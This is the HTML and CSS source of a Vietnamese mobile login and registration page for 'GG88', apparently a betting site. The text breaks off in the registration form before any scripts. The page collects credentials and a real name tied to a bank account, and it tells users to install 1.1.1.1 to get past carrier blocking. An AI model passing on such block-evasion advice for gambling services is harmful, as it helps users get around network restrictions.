<!DOCTYPE html>
<html lang="vi">
<head>
  <meta charset="UTF-8" />
  <meta name="viewport" content="width=device-width, initial-scale=1.0, minimum-scale=1.0, maximum-scale=1.0, user-scalable=no, viewport-fit=cover" />
  <title>❖ GG88</title>
  <link rel="icon" type="image/svg+xml" href="data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg' viewBox='0 0 64 64'%3E%3Crect width='64' height='64' rx='14' fill='%2318b792'/%3E%3Ctext x='50%25' y='54%25' dominant-baseline='middle' text-anchor='middle' font-family='Arial,sans-serif' font-weight='900' font-size='30' fill='%23ffffff'%3EGG%3C/text%3E%3C/svg%3E" />
  <style>
    *, *::before, *::after {
      box-sizing: border-box;
      margin: 0;
      padding: 0;
      font-family: "Helvetica Neue", Helvetica, Arial, sans-serif;
      -webkit-tap-highlight-color: transparent;
      -webkit-text-size-adjust: 100%;
      touch-action: manipulation;
    }

    html, body {
      width: 100%;
      min-height: 100vh;
      background-color: #ffffff;
      -webkit-font-smoothing: antialiased;
      overflow-x: hidden;
      overscroll-behavior-x: none;
    }

    input, button {
      font-family: inherit;
    }

    /* Ẩn con mắt và nút xóa mặc định của trình duyệt Microsoft Edge */
    input::-ms-reveal,
    input::-ms-clear {
      display: none;
    }

    /* Khung chuẩn 480px; trên điện thoại tự co giãn 100% màn hình */
    .mobile-shell {
      width: 100%;
      max-width: 480px;
      min-height: 100vh;
      margin: 0 auto;
      background: linear-gradient(180deg, #d2f8ee 0%, #e4fbf4 195px, #ecfdf8 400px, #e4faf3 600px, #d6f6ed 100%);
      position: relative;
      overflow-x: clip;
      overscroll-behavior-x: none;
    }

    /* Cụm Header + Banner + Tab ghim cố định */
    .sticky-top {
      position: sticky;
      top: 0;
      z-index: 100;
      width: 100%;
      background: linear-gradient(180deg, #d2f8ee 0%, #e2faf3 165px);
      padding: 8px 26px 2px;
    }

    /* Header: Nút Back + Logo GG88 */
    .header {
      position: relative;
      display: flex;
      align-items: center;
      justify-content: center;
      height: 70px;
      margin-bottom: 2px;
    }

    .btn-back {
      position: absolute;
      left: 0;
      top: 16px;
      width: 28px;
      height: 28px;
      border: none;
      background: transparent;
      cursor: pointer;
      display: flex;
      align-items: center;
      justify-content: center;
    }

    .btn-back img {
      width: 28px;
      height: 28px;
      object-fit: contain;
    }

    .main-logo {
      height: 70px;
      object-fit: contain;
    }

    /* Banner Đại Sứ Thương Hiệu */
    .sponsor-banner {
      width: 100%;
      padding: 0 0 2px;
    }

    .sponsor-banner img {
      width: 100%;
      height: auto;
      display: block;
    }

    /* Thanh chuyển Tab */
    .tab-switcher {
      position: relative;
      display: flex;
      background: #ffffff;
      border: 1px solid #63d7ba;
      border-radius: 999px;
      height: 46px;
      margin-bottom: 8px;
      overflow: hidden;
    }

    .tab-pill {
      position: absolute;
      top: 0;
      left: 0;
      width: 50%;
      height: 100%;
      border-radius: 999px;
      background: linear-gradient(90deg, #48dec0 0%, #16b58f 100%);
      transition: transform 0.28s cubic-bezier(0.25, 0.8, 0.25, 1);
      z-index: 1;
    }

    .tab-switcher.is-register .tab-pill {
      transform: translateX(100%);
    }

    .tab-btn {
      position: relative;
      z-index: 2;
      flex: 1;
      height: 100%;
      border: none;
      outline: none;
      background: transparent;
      font-size: 18px;
      font-weight: 600;
      color: #7d858c;
      cursor: pointer;
      transition: color 0.25s ease;
      text-transform: uppercase;
      letter-spacing: 0.2px;
    }

    .tab-btn.active {
      color: #ffffff;
      font-weight: 700;
    }

    /* Vùng nội dung cuộn bên dưới */
    .scroll-body {
      width: 100%;
      padding: 4px 26px 0;
      overflow-x: hidden;
      background: transparent;
      overscroll-behavior-x: none;
    }

    /* Mở rộng 18px mỗi bên để viền tỏa của nút ĐĂNG NHẬP không bị cắt mép */
    .slides-viewport {
      width: calc(100% + 36px);
      margin-left: -18px;
      overflow: hidden;
      overscroll-behavior-x: none;
      transition: height 0.28s cubic-bezier(0.25, 0.8, 0.25, 1);
    }

    .slides-track {
      display: flex;
      width: 200%;
      transition: transform 0.28s cubic-bezier(0.25, 0.8, 0.25, 1);
      align-items: flex-start;
    }

    .slides-track.show-register {
      transform: translateX(-50%);
    }

    .slide-pane {
      width: 50%;
      padding: 0 18px;
    }

    .form-fields-collapse {
      overflow: hidden;
      transition: height 0.28s cubic-bezier(0.25, 0.8, 0.25, 1);
    }

    /* 2 trường tài khoản & mật khẩu */
    .field-block {
      width: 100%;
      margin-bottom: 16px;
    }

    .input-group {
      position: relative;
      display: flex;
      align-items: center;
      background: #ffffff;
      border: 1px solid #67d8bc;
      border-radius: 10px;
      height: 48px;
      padding: 0 12px;
      transition: border-color 0.2s, box-shadow 0.2s;
    }

    .input-group:focus-within {
      border-color: #17b792;
      box-shadow: 0 0 0 2px rgba(23, 183, 146, 0.14);
    }

    .field-block.has-error .input-group {
      border-color: #ee0a24;
    }

    .input-icon {
      width: 29px;
      height: 29px;
      margin-right: 10px;
      flex-shrink: 0;
      color: #1ec19a;
      display: flex;
      align-items: center;
      justify-content: center;
    }

    .req-star {
      color: #ee0a24;
      font-size: 15px;
      font-weight: 400;
      margin-right: 4px;
      line-height: 1;
      flex-shrink: 0;
      user-select: none;
    }

    .input-wrap {
      position: relative;
      flex: 1;
      height: 100%;
      display: flex;
      align-items: center;
      min-width: 0;
    }

    .input-wrap input {
      width: 100%;
      height: 100%;
      border: none;
      outline: none;
      font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, "Helvetica Neue", Arial, sans-serif;
      font-size: 16px;
      font-weight: 400;
      color: #848d96;
      background: transparent;
      position: relative;
      z-index: 2;
      transition: color 0.15s ease;
    }

    /* Ấn vào ô nào thì chữ trong ô đó đậm và tối màu lên */
    .input-group:focus-within input {
      color: #22252a;
      font-weight: 500;
    }

    .fake-placeholder {
      position: absolute;
      left: 0;
      top: 50%;
      transform: translateY(-50%);
      display: flex;
      align-items: center;
      font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, "Helvetica Neue", Arial, sans-serif;
      font-size: 15px;
      font-weight: 400;
      color: #7d8085;
      pointer-events: none;
      z-index: 1;
      white-space: nowrap;
      overflow: hidden;
      text-overflow: ellipsis;
      max-width: 100%;
    }

    .input-wrap input:not(:placeholder-shown) + .fake-placeholder {
      display: none;
    }

    /* Nút xóa nhanh (x) tròn màu xám khi ô có chữ */
    .clear-btn {
      display: none;
      width: 17px;
      height: 17px;
      border: none;
      border-radius: 50%;
      background: #c8c9cc;
      color: #ffffff;
      cursor: pointer;
      align-items: center;
      justify-content: center;
      flex-shrink: 0;
      margin-left: 6px;
      padding: 0;
      z-index: 3;
    }

    .input-group.has-value .clear-btn {
      display: flex;
    }

    .toggle-pwd {
      background: none;
      border: none;
      cursor: pointer;
      padding: 2px 2px 2px 6px;
      display: flex;
      align-items: center;
      justify-content: center;
      flex-shrink: 0;
      z-index: 3;
    }

    .error-msg {
      display: none;
      align-items: flex-start;
      gap: 5px;
      font-size: 13.5px;
      font-weight: 400;
      color: #ee0a24;
      margin-top: 6px;
      padding-left: 2px;
      line-height: 1.35;
    }

    .error-msg svg {
      flex-shrink: 0;
      margin-top: 2px;
    }

    .field-block.has-error .error-msg {
      display: flex;
    }

    /* Checkbox Ghi nhớ */
    .remember-row {
      width: 100%;
      display: flex;
      align-items: center;
      margin: 0 0 18px;
      cursor: pointer;
      user-select: none;
    }

    .custom-checkbox {
      width: 16px;
      height: 16px;
      border: 1.5px solid #b5c4c0;
      border-radius: 3px;
      margin-right: 8px;
      display: flex;
      align-items: center;
      justify-content: center;
      background: #ffffff;
      flex-shrink: 0;
    }

    .custom-checkbox.checked {
      background: #1ec19a;
      border-color: #1ec19a;
    }

    .custom-checkbox svg {
      display: none;
      width: 10.5px;
      height: 10.5px;
      stroke: #ffffff;
      stroke-width: 3;
      fill: none;
    }

    .custom-checkbox.checked svg {
      display: block;
    }

    .remember-row span {
      font-size: 14.5px;
      font-weight: 400;
      color: #5f6664;
    }

    /* Thanh độ mạnh mật khẩu (Tab Đăng Ký) */
    .pwd-strength {
      width: 100%;
      display: flex;
      align-items: center;
      margin: -2px 0 15px;
      gap: 18px;
    }

    .pwd-strength-label {
      font-size: 13.5px;
      color: #7c8a87;
      white-space: nowrap;
    }

    .strength-bars {
      display: flex;
      flex: 1;
      gap: 6px;
    }

    .strength-bar {
      height: 6px;
      flex: 1;
      background: #e3ecea;
      border-radius: 4px;
      transition: background 0.2s;
    }

    .strength-bar.weak { background: #ff5b5b; }
    .strength-bar.medium { background: #ffb82e; }
    .strength-bar.strong { background: #1ec097; }

    /* Nhắc nhở màu vàng dưới Họ Tên */
    .fullname-hint {
      width: 100%;
      font-size: 13px;
      color: #f2b318;
      margin: -4px 0 15px;
      line-height: 1.35;
    }

    /* Điều khoản 18 tuổi */
    .agree-row {
      width: 100%;
      display: flex;
      align-items: flex-start;
      margin: 0 0 16px;
      cursor: pointer;
      user-select: none;
    }

    .agree-row .custom-checkbox {
      margin-top: 2px;
    }

    .agree-text {
      font-size: 13.5px;
      color: #556461;
      line-height: 1.4;
    }

    .agree-text a {
      color: #18b68e;
      text-decoration: none;
      font-weight: 600;
    }

    /* Hiệu ứng thu nhỏ - phóng to kèm viền tỏa sắc nét */
    @keyframes btnPulseRing {
      0% {
        transform: scale(0.97);
        box-shadow: 0 0 0 0 rgba(27, 195, 152, 0.65), inset 0 1px 0 rgba(255, 255, 255, 0.35);
      }
      70% {
        transform: scale(1);
        box-shadow: 0 0 0 9px rgba(27, 195, 152, 0), inset 0 1px 0 rgba(255, 255, 255, 0.35);
      }
      100% {
        transform: scale(0.97);
        box-shadow: 0 0 0 0 rgba(27, 195, 152, 0), inset 0 1px 0 rgba(255, 255, 255, 0.35);
      }
    }

    .btn-submit {
      width: 100%;
      height: 54px;
      border: none;
      border-radius: 10px;
      background: linear-gradient(180deg, #45e0ba 0%, #1bbd95 52%, #11a581 100%);
      color: #ffffff;
      font-size: 18px;
      font-weight: 700;
      letter-spacing: 0.4px;
      cursor: pointer;
      animation: btnPulseRing 1.5s infinite;
      will-change: transform, box-shadow;
    }

    .btn-submit:disabled {
      opacity: 0.75;
      cursor: not-allowed;
    }

    /* Khu vực Đăng Nhập Nhanh (Face ID / Vân tay) */
    .quick-login-section {
      margin-top: 22px;
      text-align: center;
    }

    .quick-login-divider {
      display: flex;
      align-items: center;
      justify-content: center;
      gap: 12px;
    }

    .quick-login-divider span {
      font-size: 14px;
      font-weight: 400;
      color: #666c6a;
      white-space: nowrap;
    }

    .quick-login-btn {
      position: relative;
      width: 62px;
      height: 62px;
      margin: 18px auto 2px;
      border: none;
      border-radius: 50%;
      background: transparent;
      cursor: pointer;
      display: flex;
      align-items: center;
      justify-content: center;
      padding: 0;
    }

    .quick-login-btn:active {
      transform: scale(0.94);
    }

    .quick-login-btn .face-bg {
      width: 100%;
      height: 100%;
      object-fit: contain;
      display: block;
    }

    .quick-login-btn .face-icon {
      position: absolute;
      width: 44px;
      height: 44px;
      pointer-events: none;
    }

    /* Giữ khoảng đệm đáy thật trong khối tĩnh */
    #loginStaticPart,
    #registerStaticPart {
      padding-bottom: 12px;
    }

    /* Khu vực Tải App 1.1.1.1 */
    .warp-section {
      margin-top: 22px;
      text-align: center;
    }

    .warp-btn {
      display: inline-block;
      width: 75%;
    }

    .warp-btn img {
      width: 100%;
      height: auto;
      display: block;
    }

    .warp-note {
      margin-top: 8px;
      font-size: 14.5px;
      font-weight: 400;
      color: #f0ad0e;
      line-height: 1.4;
      padding: 0 2px;
    }

    /* 3 icon chức năng */
    .quick-actions {
      width: 84%;
      margin: 18px auto 0;
      display: flex;
      justify-content: space-between;
      align-items: flex-start;
    }

    .quick-actions.two-items {
      width: 56%;
    }

    .action-item {
      display: flex;
      flex-direction: column;
      align-items: center;
      text-decoration: none;
      font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, "Helvetica Neue", Arial, sans-serif;
      color: #5f6664;
      font-size: 13.5px;
      font-weight: 400;
      line-height: 1.25;
      gap: 6px;
      white-space: nowrap;
    }

    .action-item img {
      width: 52px;
      height: 52px;
      border-radius: 12px;
      object-fit: cover;
    }

    /* Thanh tải app iOS / Android */
    .app-download-bar {
      position: relative;
      width: 96%;
      margin: 8px auto 10px;
      cursor: pointer;
      display: flex;
      align-items: center;
      justify-content: center;
    }

    .app-download-bar img {
      width: 100%;
      height: auto;
      display: block;
    }

    .app-download-text {
      position: absolute;
      inset: 0;
      display: flex;
      flex-direction: column;
      align-items: center;
      justify-content: center;
      text-align: center;
      padding: 0 46px;
      pointer-events: none;
      letter-spacing: -0.1px;
    }

    .app-download-text .line1 {
      font-size: 12.8px;
      font-weight: 700;
      color: #15b890;
      line-height: 1.3;
    }

    .app-download-text .line2 {
      font-size: 11.4px;
      font-weight: 600;
      color: #4f5d5a;
      line-height: 1.3;
      margin-top: 2px;
    }

    /* Poster cầu thủ phía dưới cùng */
    .bottom-poster {
      width: 100%;
    }

    .bottom-poster img {
      width: 100%;
      height: auto;
      display: block;
    }

    /* Màn hình xoay Đang xử lý */
    @keyframes spinLoader {
      to { transform: rotate(360deg); }
    }

    .loading-overlay {
      display: none;
      position: fixed;
      inset: 0;
      background: rgba(0, 0, 0, 0.72);
      z-index: 9999;
      flex-direction: column;
      align-items: center;
      justify-content: center;
      gap: 14px;
    }

    .loading-overlay.active {
      display: flex;
    }

    .spinner-ring {
      width: 48px;
      height: 48px;
      border: 4px solid rgba(255, 255, 255, 0.25);
      border-top-color: #1ec19a;
      border-radius: 50%;
      animation: spinLoader 0.8s linear infinite;
    }

    .loading-text {
      color: #ffffff;
      font-size: 15.5px;
      font-weight: 600;
      letter-spacing: 0.2px;
    }
  </style>
</head>
<body>
  <div class="mobile-shell">
    <!-- Cụm Header + Banner + Tab ghim cố định -->
    <div class="sticky-top">
      <header class="header">
        <button type="button" class="btn-back" onclick="history.back()" aria-label="Quay lại">
          <img src="icon_dlzc_fh.avif" alt="Back" />
        </button>
        <img src="img_dlzc_logo.png" alt="GG88 Vươn Tầm Đẳng Cấp" class="main-logo" />
      </header>

      <section class="sponsor-banner">
        <img src="2107441966781865986.png" data-base="2107441966781865986" data-exts="avif,webp,jpg,jpeg" onerror="tryNextExt(this)" alt="Đại Sứ Thương Hiệu Athletic Club Năm 2026-2027 GG88" />
      </section>

      <div class="tab-switcher" id="tabSwitcher">
        <div class="tab-pill"></div>
        <button type="button" class="tab-btn active" id="tabLogin" onclick="handleTabClick('login')">ĐĂNG NHẬP</button>
        <button type="button" class="tab-btn" id="tabRegister" onclick="handleTabClick('register')">ĐĂNG KÝ</button>
      </div>
    </div>

    <!-- Phần nội dung cuộn bên dưới -->
    <main class="scroll-body">
      <div class="slides-viewport" id="slidesViewport">
        <div class="slides-track" id="slidesTrack">
          
          <!-- TAB 1: ĐĂNG NHẬP -->
          <div class="slide-pane" id="paneLogin">
            <form id="loginForm" novalidate onsubmit="handleLogin(event)">
              <div class="form-fields-collapse" id="loginFieldsCollapse">
                <div class="field-block" id="loginUserBlock">
                  <div class="input-group" id="loginUserGroup">
                    <span class="input-icon">
                      <svg width="29" height="29" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.45">
                        <circle cx="12" cy="12" r="10.2"></circle>
                        <circle cx="12" cy="9.2" r="3.1"></circle>
                        <path d="M6.2 18.6c1.4-2.3 3.4-3.5 5.8-3.5s4.4 1.2 5.8 3.5"></path>
                      </svg>
                    </span>
                    <span class="req-star">*</span>
                    <div class="input-wrap">
                      <input type="text" id="loginUsername" placeholder=" " oninput="onFieldInput('loginUsername', 'loginUserBlock', 'loginUserGroup')" onblur="validateField('loginUsername', 'loginUserBlock')" />
                      <span class="fake-placeholder">Nhập Tên tài khoản</span>
                    </div>
                    <button type="button" class="clear-btn" onclick="clearField('loginUsername', 'loginUserBlock', 'loginUserGroup')" aria-label="Xóa">
                      <svg width="9.5" height="9.5" viewBox="0 0 12 12" stroke="#ffffff" stroke-width="2" stroke-linecap="round">
                        <line x1="2.5" y1="2.5" x2="9.5" y2="9.5"></line>
                        <line x1="9.5" y1="2.5" x2="2.5" y2="9.5"></line>
                      </svg>
                    </button>
                  </div>
                  <div class="error-msg">
                    <svg width="14" height="14" viewBox="0 0 24 24" fill="#ee0a24"><circle cx="12" cy="12" r="10"/><line x1="12" y1="7" x2="12" y2="13" stroke="#fff" stroke-width="2.2" stroke-linecap="round"/><circle cx="12" cy="16.5" r="1.2" fill="#fff"/></svg>
                    <span>Tài khoản không được để trống</span>
                  </div>
                </div>

                <div class="field-block" id="loginPwdBlock">
                  <div class="input-group" id="loginPwdGroup">
                    <span class="input-icon">
                      <svg width="29" height="29" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.45">
                        <circle cx="12" cy="12" r="10.2"></circle>
                        <rect x="8.1" y="10.9" width="7.8" height="5.9" rx="1.3"></rect>
                        <path d="M9.8 10.9V8.8a2.2 2.2 0 0 1 4.4 0v2.1"></path>
                      </svg>
                    </span>
                    <span class="req-star">*</span>
                    <div class="input-wrap">
                      <input type="password" id="loginPassword" placeholder=" " oninput="onFieldInput('loginPassword', 'loginPwdBlock', 'loginPwdGroup')" onblur="validateField('loginPassword', 'loginPwdBlock')" />
                      <span class="fake-placeholder">Mật khẩu</span>
                    </div>
                    <button type="button" class="clear-btn" onclick="clearField('loginPassword', 'loginPwdBlock', 'loginPwdGroup')" aria-label="Xóa">
                      <svg width="9.5" height="9.5" viewBox="0 0 12 12" stroke="#ffffff" stroke-width="2" stroke-linecap="round">
                        <line x1="2.5" y1="2.5" x2="9.5" y2="9.5"></line>
                        <line x1="9.5" y1="2.5" x2="2.5" y2="9.5"></line>
                      </svg>
                    </button>
                    <button type="button" class="toggle-pwd" onclick="togglePassword('loginPassword', this)" aria-label="Hiện mật khẩu">
                      <svg width="24" height="24" viewBox="0 0 24 24" fill="none">
                        <path d="M12 4.5C6 4.5 1.5 9.2 0.5 12c1 2.8 5.5 7.5 11.5 7.5s10.5-4.7 11.5-7.5c-1-2.8-5.5-7.5-11.5-7.5z" fill="#9ea9a6"/>
                        <circle cx="12" cy="12" r="3.8" fill="#ffffff"/>
                        <circle cx="12" cy="12" r="1.9" fill="#9ea9a6"/>
                        <line x1="2.5" y1="21.5" x2="21.5" y2="2.5" stroke="#ffffff" stroke-width="2.8" stroke-linecap="round"/>
                        <line x1="2.5" y1="21.5" x2="21.5" y2="2.5" stroke="#9ea9a6" stroke-width="1.7" stroke-linecap="round"/>
                      </svg>
                    </button>
                  </div>
                  <div class="error-msg">
                    <svg width="14" height="14" viewBox="0 0 24 24" fill="#ee0a24"><circle cx="12" cy="12" r="10"/><line x1="12" y1="7" x2="12" y2="13" stroke="#fff" stroke-width="2.2" stroke-linecap="round"/><circle cx="12" cy="16.5" r="1.2" fill="#fff"/></svg>
                    <span>Mật khẩu không được để trống</span>
                  </div>
                </div>

                <div class="remember-row" onclick="toggleCheckbox('rememberCheck')">
                  <div class="custom-checkbox checked" id="rememberCheck">
                    <svg viewBox="0 0 24 24"><polyline points="20 6 9 17 4 12"></polyline></svg>
                  </div>
                  <span>Ghi nhớ tài khoản mật khẩu</span>
                </div>
              </div>

              <div id="loginStaticPart">
                <button type="submit" class="btn-submit" id="btnLoginSubmit">ĐĂNG NHẬP</button>

                <!-- Đăng Nhập Nhanh -->
                <div class="quick-login-section">
                  <div class="quick-login-divider">
                    <svg width="86" height="14" viewBox="0 0 86 14" fill="none">
                      <line x1="0" y1="7" x2="68" y2="7" stroke="#9ea4a2" stroke-width="1.1"/>
                      <rect x="69" y="3" width="8" height="8" transform="rotate(45 73 7)" stroke="#9ea4a2" stroke-width="1.25" fill="#e7fcf6"/>
                      <rect x="75" y="3" width="8" height="8" transform="rotate(45 79 7)" stroke="#9ea4a2" stroke-width="1.25" fill="#e7fcf6"/>
                    </svg>
                    <span>Đăng Nhập Nhanh</span>
                    <svg width="86" height="14" viewBox="0 0 86 14" fill="none">
                      <rect x="3" y="3" width="8" height="8" transform="rotate(45 7 7)" stroke="#9ea4a2" stroke-width="1.25" fill="#e7fcf6"/>
                      <rect x="9" y="3" width="8" height="8" transform="rotate(45 13 7)" stroke="#9ea4a2" stroke-width="1.25" fill="#e7fcf6"/>
                      <line x1="18" y1="7" x2="86" y2="7" stroke="#9ea4a2" stroke-width="1.1"/>
                    </svg>
                  </div>
                  <button type="button" class="quick-login-btn" onclick="handleQuickLogin()" aria-label="Đăng Nhập Nhanh">
                    <img class="face-bg" src="img_dlzc_db.png" data-base="img_dlzc_db" data-exts="avif,webp,jpg,jpeg" onerror="tryNextExt(this)" alt="" />
                    <svg class="face-icon" viewBox="0 0 44 44" fill="none">
                      <!-- 4 góc khung quét -->
                      <path d="M5 13V8.5A3.5 3.5 0 0 1 8.5 5H13" stroke="#15b992" stroke-width="3.2" stroke-linecap="round"/>
                      <path d="M31 5h4.5A3.5 3.5 0 0 1 39 8.5V13" stroke="#15b992" stroke-width="3.2" stroke-linecap="round"/>
                      <path d="M5 31v4.5A3.5 3.5 0 0 0 8.5 39H13" stroke="#15b992" stroke-width="3.2" stroke-linecap="round"/>
                      <path d="M39 31v4.5a3.5 3.5 0 0 1-3.5 3.5H31" stroke="#15b992" stroke-width="3.2" stroke-linecap="round"/>
                      <!-- Khuôn mặt giữa -->
                      <path d="M13 21.6c0-5 3.9-8.8 9-8.8s9 3.8 9 8.8c0 5.3-3.7 9.6-9 9.6s-9-4.3-9-9.6Z" stroke="#15b992" stroke-width="2.4"/>
                      <!-- Hai cung mày cong đều -->
                      <path d="M14.5 18.4c2.4-2.1 5.1-2.1 7.2 0" stroke="#15b992" stroke-width="2.3" stroke-linecap="round"/>
                      <path d="M22.3 18.4c2.1-2.1 4.8-2.1 7.2 0" stroke="#15b992" stroke-width="2.3" stroke-linecap="round"/>
                      <!-- Mắt và miệng -->
                      <circle cx="18.6" cy="21.8" r="1.45" fill="#15b992"/>
                      <circle cx="25.4" cy="21.8" r="1.45" fill="#15b992"/>
                      <path d="M19 26.2c.8 1 1.8 1.5 3 1.5s2.2-.5 3-1.5" stroke="#15b992" stroke-width="2.2" stroke-linecap="round"/>
                    </svg>
                  </button>
                </div>

                <div class="warp-section">
                  <a href="https://1.1.1.1/" target="_blank" rel="noopener" class="warp-btn">
                    <img src="btn_dlzc_app.png" alt="Tải App 1.1.1.1" />
                  </a>
                  <p class="warp-note">Tải 1.1.1.1 để truy cập web chính hãng, không lo bị<br>nhà mạng chặn.</p>
                </div>

                <div class="quick-actions">
                  <a href="#forgot" class="action-item">
                    <img src="icon_dlzc_wjmm.png" alt="Quên Mật Khẩu" />
                    <span>Quên Mật Khẩu</span>
                  </a>
                  <a href="#support" class="action-item">
                    <img src="icon_dlzc_kf.png" alt="Liên Hệ CSKH" />
                    <span>Liên Hệ CSKH</span>
                  </a>
                  <a href="#demo" class="action-item">
                    <img src="icon_dlzc_sw.png" alt="Chơi Thử" />
                    <span>Chơi Thử</span>
                  </a>
                </div>
              </div>
            </form>
          </div>

          <!-- TAB 2: ĐĂNG KÝ -->
          <div class="slide-pane" id="paneRegister">
            <form id="registerForm" novalidate onsubmit="handleRegister(event)">
              <div class="form-fields-collapse" id="registerFieldsCollapse">
                <div class="field-block" id="regUserBlock">
                  <div class="input-group" id="regUserGroup">
                    <span class="input-icon">
                      <svg width="29" height="29" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.45">
                        <circle cx="12" cy="12" r="10.2"></circle>
                        <circle cx="12" cy="9.2" r="3.1"></circle>
                        <path d="M6.2 18.6c1.4-2.3 3.4-3.5 5.8-3.5s4.4 1.2 5.8 3.5"></path>
                      </svg>
                    </span>
                    <span class="req-star">*</span>
                    <div class="input-wrap">
                      <input type="text" id="regUsername" placeholder=" " oninput="onFieldInput('regUsername', 'regUserBlock', 'regUserGroup')" onblur="validateField('regUsername', 'regUserBlock')" />
                      <span class="fake-placeholder">Nhập Tên tài khoản</span>
                    </div>
                    <button type="button" class="clear-btn" onclick="clearField('regUsername', 'regUserBlock', 'regUserGroup')" aria-label="Xóa">
                      <svg width="9.5" height="9.5" viewBox="0 0 12 12" stroke="#ffffff" stroke-width="2" stroke-linecap="round">
                        <line x1="2.5" y1="2.5" x2="9.5" y2="9.5"></line>
                        <line x1="9.5" y1="2.5" x2="2.5" y2="9.5"></line>
                      </svg>
                    </button>
                  </div>
                  <div class="error-msg">
                    <svg width="14" height="14" viewBox="0 0 24 24" fill="#ee0a24"><circle cx="12" cy="12" r="10"/><line x1="12" y1="7" x2="12" y2="13" stroke="#fff" stroke-width="2.2" stroke-linecap="round"/><circle cx="12" cy="16.5" r="1.2" fill="#fff"/></svg>
                    <span>Tài khoản không được để trống</span>
                  </div>
                </div>

                <div class="field-block" id="regPwdBlock">
                  <div class="input-group" id="regPwdGroup">
                    <span class="input-icon">
                      <svg width="29" height="29" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.45">
                        <circle cx="12" cy="12" r="10.2"></circle>
                        <rect x="8.1" y="10.9" width="7.8" height="5.9" rx="1.3"></rect>
                        <path d="M9.8 10.9V8.8a2.2 2.2 0 0 1 4.4 0v2.1"></path>
                      </svg>
                    </span>
                    <span class="req-star">*</span>
                    <div class="input-wrap">
                      <input type="password" id="regPassword" placeholder=" " oninput="onFieldInput('regPassword', 'regPwdBlock', 'regPwdGroup'); checkPasswordStrength(this.value)" onblur="validateField('regPassword', 'regPwdBlock')" />
                      <span class="fake-placeholder">Nhập mật khẩu</span>
                    </div>
                    <button type="button" class="clear-btn" onclick="clearField('regPassword', 'regPwdBlock', 'regPwdGroup')" aria-label="Xóa">
                      <svg width="9.5" height="9.5" viewBox="0 0 12 12" stroke="#ffffff" stroke-width="2" stroke-linecap="round">
                        <line x1="2.5" y1="2.5" x2="9.5" y2="9.5"></line>
                        <line x1="9.5" y1="2.5" x2="2.5" y2="9.5"></line>
                      </svg>
                    </button>
                    <button type="button" class="toggle-pwd" onclick="togglePassword('regPassword', this)" aria-label="Hiện mật khẩu">
                      <svg width="24" height="24" viewBox="0 0 24 24" fill="none">
                        <path d="M12 4.5C6 4.5 1.5 9.2 0.5 12c1 2.8 5.5 7.5 11.5 7.5s10.5-4.7 11.5-7.5c-1-2.8-5.5-7.5-11.5-7.5z" fill="#9ea9a6"/>
                        <circle cx="12" cy="12" r="3.8" fill="#ffffff"/>
                        <circle cx="12" cy="12" r="1.9" fill="#9ea9a6"/>
                        <line x1="2.5" y1="21.5" x2="21.5" y2="2.5" stroke="#ffffff" stroke-width="2.8" stroke-linecap="round"/>
                        <line x1="2.5" y1="21.5" x2="21.5" y2="2.5" stroke="#9ea9a6" stroke-width="1.7" stroke-linecap="round"/>
                      </svg>
                    </button>
                  </div>
                  <div class="error-msg">
                    <svg width="14" height="14" viewBox="0 0 24 24" fill="#ee0a24"><circle cx="12" cy="12" r="10"/><line x1="12" y1="7" x2="12" y2="13" stroke="#fff" stroke-width="2.2" stroke-linecap="round"/><circle cx="12" cy="16.5" r="1.2" fill="#fff"/></svg>
                    <span>Mật khẩu không được để trống</span>
                  </div>
                </div>

                <div class="pwd-strength">
                  <span class="pwd-strength-label">Độ mạnh mật khẩu</span>
                  <div class="strength-bars">
                    <div class="strength-bar" id="bar1"></div>
                    <div class="strength-bar" id="bar2"></div>
                    <div class="strength-bar" id="bar3"></div>
                  </div>
                </div>

                <div class="field-block" id="regNameBlock">
                  <div class="input-group" id="regNameGroup">
                    <span class="input-icon">
                      <svg width="26" height="26" viewBox="0 0 24 24" fill="none">
                        <rect x="2" y="4" width="20" height="16" rx="3" fill="#25c39c"/>
                        <circle cx="8.5" cy="10.2" r="2.1" fill="#ffffff"/>
                        <path d="M5.2 15.8c.6-1.5 1.9-2.2 3.3-2.2s2.7.7 3.3 2.2" fill="#ffffff"/>
                        <rect x="13.5" y="9" width="5.5" height="1.8" rx="0.9" fill="#ffffff"/>
                        <rect x="13.5" y="13" width="4.2" height="1.8" rx="0.9" fill="#ffffff"/>
                      </svg>
                    </span>
                    <span class="req-star">*</span>
                    <div class="input-wrap">
                      <input type="text" id="regFullname" placeholder=" " oninput="this.value = this.value.toUpperCase(); onFieldInput('regFullname', 'regNameBlock', 'regNameGroup')" onblur="validateField('regFullname', 'regNameBlock')" />
                      <span class="fake-placeholder">Vui lòng nhập Họ và Tên thật của bạn</span>
                    </div>
                    <button type="button" class="clear-btn" onclick="clearField('regFullname', 'regNameBlock', 'regNameGroup')" aria-label="Xóa">
                      <svg width="9.5" height="9.5" viewBox="0 0 12 12" stroke="#ffffff" stroke-width="2" stroke-linecap="round">
                        <line x1="2.5" y1="2.5" x2="9.5" y2="9.5"></line>
                        <line x1="9.5" y1="2.5" x2="2.5" y2="9.5"></line>
                      </svg>
                    </button>
                  </div>
                  <div class="error-msg">
                    <svg width="14" height="14" viewBox="0 0 24 24" fill="#ee0a24"><circle cx="12" cy="12" r="10"/><line x1="12" y1="7" x2="12" y2="13" stroke="#fff" stroke-width="2.2" stroke-linecap="round"/><circle cx="12" cy="16.5" r="1.2" fill="#fff"/></svg>
                    <span>Họ tên không được để trống</span>
                  </div>
                </div>

                <p class="fullname-hint">Phải trùng tên với tài khoản ngân hàng rút tiền, chỉ viết hoa.</p>

                <div class="agree-row" onclick="toggleCheckbox('agreeCheck')">
                  <div class="custom-checkbox checked" id="agreeCheck">
                    <svg viewBox="0 0 24 24"><polyline points="20 6 9 17 4 12"></polyline></svg>
                  </div>
                  <div class="agree-text">
                    Tôi trên 18 tuổi, đã đọc và đồng ý với <a href="#" onclick="event.stopPropagation()">《Thỏa thuận đăng ký người dùng》</a>
                  </div>
                </div>
              </div>

              <div id="registerStaticPart">
                <button type="submit" class="btn-submit" id="btnRegisterSubmit">ĐĂNG KÝ</button>

